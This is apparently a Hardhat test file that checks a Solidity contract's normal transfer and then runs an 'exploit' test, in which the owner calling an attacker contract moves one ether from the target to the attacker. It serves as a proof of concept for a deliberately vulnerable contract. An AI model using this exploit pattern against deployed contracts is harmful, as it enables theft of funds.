const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("MyContract", function () {
  let owner, attacker, recipient;
  let target, attackContract;
  let targetAddress;
  const amount = "1000000000000000000";

  async function deployedAddress(contract) {
    if (contract.waitForDeployment) {
      await contract.waitForDeployment();
      return await contract.getAddress();
    }
    await contract.deployed();
    return contract.address;
  }

  async function balance(address) {
    return BigInt((await ethers.provider.getBalance(address)).toString());
  }

  beforeEach(async function () {
    [owner, attacker, recipient] = await ethers.getSigners();

    const Target = await ethers.getContractFactory("MyContract", owner);
    target = await Target.deploy();
    targetAddress = await deployedAddress(target);

    const Attacker = await ethers.getContractFactory("Attacker", attacker);
    attackContract = await Attacker.deploy(targetAddress);
    await deployedAddress(attackContract);

    // Fund the target directly because it has no payable fallback.
    await network.provider.send("hardhat_setBalance", [
      targetAddress,
      "0x8ac7230489e80000", // 10 ETH
    ]);
  });

  it("functional check", async function () {
    const beforeRecipient = await balance(recipient.address);
    const beforeTarget = await balance(targetAddress);

    const tx = await target.connect(owner).sendTo(recipient.address, amount);
    await tx.wait();

    expect(await balance(recipient.address)).to.equal(
      beforeRecipient + BigInt(amount)
    );
    expect(await balance(targetAddress)).to.equal(
      beforeTarget - BigInt(amount)
    );
  });

  it("exploit", async function () {
    const beforeAttacker = await balance(attacker.address);
    const beforeTarget = await balance(targetAddress);

    // The owner initiates the transaction through the intermediary.
    const tx = await attackContract.connect(owner).attack(amount);
    await tx.wait();

    expect(await balance(attacker.address)).to.equal(
      beforeAttacker + BigInt(amount)
    );
    expect(await balance(targetAddress)).to.equal(
      beforeTarget - BigInt(amount)
    );
  });
});
